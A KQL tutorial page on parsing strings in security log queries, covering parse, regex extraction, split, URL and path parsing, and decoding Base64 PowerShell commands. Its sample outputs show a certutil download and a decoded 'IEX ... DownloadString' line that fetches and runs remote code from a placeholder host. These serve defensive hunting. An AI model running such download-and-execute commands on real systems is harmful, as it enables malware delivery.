---
title: Parsing strings
group: Querying
summary: Turn free text into columns - parse with a pattern, parse-where, extract and extract_all with regular expressions, split, the string functions you'll use daily, parse_url, parse_path, and decoding Base64.
---
A lot of security data arrives as text: Linux syslog lines, command lines, URLs, user agents. Before you can count or join on the parts, you have to take them out. KQL gives you a few tools, from simple to powerful.

## parse: a pattern with holes

`parse` describes the text as a pattern of fixed pieces and named holes. Each hole becomes a new column:

```kql
Syslog
| where SyslogMessage startswith "Accepted"
| parse SyslogMessage with "Accepted " Method " for " User " from " SourceIP " port " Port:int " " *
| project TimeGenerated, Method, User, SourceIP, Port
| sort by TimeGenerated asc
| take 3
```

```text
TimeGenerated        | Method    | User | SourceIP   |  Port
---------------------+-----------+------+------------+------
2026-12-01T01:19:34Z | publickey | omar | 192.0.2.52 | 50095
2026-12-01T03:23:43Z | publickey | omar | 192.0.2.52 | 63685
2026-12-01T03:49:42Z | publickey | omar | 192.0.2.52 | 42968
(3 rows)
```

- Text in quotes must appear exactly.
- A name is a hole; it takes everything up to the next fixed piece.
- `Name:int` (or `:long`, `:datetime`, `:real`) converts the hole; it's `string` if you don't say.
- `*` is a hole you don't want to keep.

When a row doesn't match the pattern, `parse` keeps the row and leaves the new columns empty (or null for numbers).

## parse-where: keep only rows that match

`parse-where` is `parse` that also drops the rows that don't match, which saves a separate `where`:

```kql
Syslog
| parse-where SyslogMessage with "Invalid user " User " from " SourceIP " port " *
| summarize Attempts = count() by SourceIP
| sort by Attempts desc, SourceIP asc
| take 3
```

```text
SourceIP      | Attempts
--------------+---------
198.51.100.66 |       36
203.0.113.111 |        6
203.0.113.116 |        5
(3 rows)
```

## Regular-expression parsing: kind=regex

When the pieces between holes vary, switch `parse` to regular-expression mode. The holes become `(.*?)`-like groups and the fixed pieces can be regular expressions:

```kql
Syslog
| where ProcessName == "sshd"
| parse kind=regex SyslogMessage with @"(Failed password for|Invalid user) (invalid user )?" User @" from " SourceIP @" port "
| where isnotempty(User)
| summarize Attempts = count() by SourceIP, User
| sort by Attempts desc, User asc
| take 4
```

```text
SourceIP      | User   | Attempts
--------------+--------+---------
198.51.100.66 | admin  |       18
198.51.100.66 | deploy |       18
198.51.100.66 | git    |       18
198.51.100.66 | root   |       18
(4 rows)
```

## extract and extract_all

`extract(regex, group, text)` returns one capture group of the first match. Use a verbatim string (`@"..."`) for the regex.

```kql
DeviceProcessEvents
| where ProcessCommandLine has_any ("http", "https")
| extend Url = extract(@"(https?://\S+)", 1, ProcessCommandLine),
         Host = extract(@"https?://([^/\s]+)", 1, ProcessCommandLine)
| project Timestamp, FileName, Url, Host
```

```text
Timestamp            | FileName     | Url                                  | Host
---------------------+--------------+--------------------------------------+-----------------------
2026-12-10T14:21:47Z | certutil.exe | https://cdn-update.example.net/a.dll | cdn-update.example.net
(1 row)
```

Notice the filter: `has "http"` alone would find nothing, because in `https://cdn-update...` the term is `https`. Terms are whole runs of letters and digits.

`extract_all(regex, text)` returns every match as an array, which is how you pull, say, every IP address out of a message:

```kql
print Message = "Connection from 198.51.100.66 to 10.30.0.5 refused, retry via 192.0.2.80"
| extend IPs = extract_all(@"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", Message)
```

```text
Message                                                                  | IPs
-------------------------------------------------------------------------+-------------------------------------------
Connection from 198.51.100.66 to 10.30.0.5 refused, retry via 192.0.2.80 | ["198.51.100.66","10.30.0.5","192.0.2.80"]
(1 row)
```

## split and string functions

`split(text, delimiter)` gives an array; index it with `[n]` (from 0, and negative numbers count from the end):

```kql
SigninLogs
| take 1
| project UserPrincipalName
| extend Parts = split(UserPrincipalName, "@")
| extend User = tostring(Parts[0]), Domain = tostring(Parts[-1])
```

```text
UserPrincipalName | Parts                   | User  | Domain
------------------+-------------------------+-------+------------
chloe@example.org | ["chloe","example.org"] | chloe | example.org
(1 row)
```

| Function | Does |
|---|---|
| `strlen(s)` | length |
| `tolower(s)`, `toupper(s)` | change case |
| `substring(s, start, length)` | part of a string, from position 0 |
| `strcat(a, b, ...)` | join strings (numbers and times are converted) |
| `strcat_delim("-", a, b)` | join with a separator |
| `replace_string(s, old, new)` | replace every exact match |
| `replace_regex(s, regex, new)` | replace using a regex; `\1` refers to a group |
| `trim(regex, s)`, `trim_start`, `trim_end` | remove a pattern from the ends |
| `indexof(s, lookup)` | position of the first match, or -1 |
| `countof(s, lookup)` | how many times it appears |
| `reverse(s)` | backwards |
| `tostring(x)`, `toint(x)`, `tolong(x)`, `toreal(x)` | convert |

## URLs and paths

`parse_url()` splits a URL into a `dynamic` object; `parse_path()` does the same for a file path:

```kql
print u = parse_url("https://cdn-update.example.net:443/a.dll?id=7"),
      p = parse_path(@"C:\Users\hana\AppData\Roaming\a.dll")
| project Host = tostring(u.Host), Path = tostring(u.Path), Query = u["Query Parameters"], Folder = tostring(p.DirectoryPath), File = tostring(p.Filename)
```

```text
Host                   | Path   | Query      | Folder                        | File
-----------------------+--------+------------+-------------------------------+------
cdn-update.example.net | /a.dll | {"id":"7"} | C:\Users\hana\AppData\Roaming | a.dll
(1 row)
```

## Decoding Base64

Attackers often hide PowerShell commands in Base64 (`-enc` or `-EncodedCommand`). PowerShell encodes the command as UTF-16 before Base64, so every other byte is zero. Decode with `base64_decode_tostring()` and remove the zero characters:

```kql
DeviceProcessEvents
| where FileName =~ "powershell.exe" and ProcessCommandLine has "-enc"
| extend Encoded = extract(@"-enc\s+([A-Za-z0-9+/=]+)", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\0", "")
| project Timestamp, DeviceName, Decoded
```

```text
Timestamp            | DeviceName             | Decoded
---------------------+------------------------+----------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | IEX (New-Object Net.WebClient).DownloadString('https://cdn-update.example.net/a')
(1 row)
```

That's real hunting: a hidden command turned back into something you can read.

## Which one to use?

| The text is... | Use |
|---|---|
| always the same shape | `parse` (or `parse-where`) |
| the same shape with some variation | `parse kind=regex` |
| one value somewhere inside | `extract` |
| several values of the same kind | `extract_all` |
| separated by one character | `split` |
| JSON | `parse_json` (see [dynamic and JSON](/kql-reference/dynamic-and-json)) |
| key=value pairs | `parse_kv` |

Parsing is slow compared with filtering, so filter first (`where SyslogMessage has "Failed"`) and parse the rows that are left.
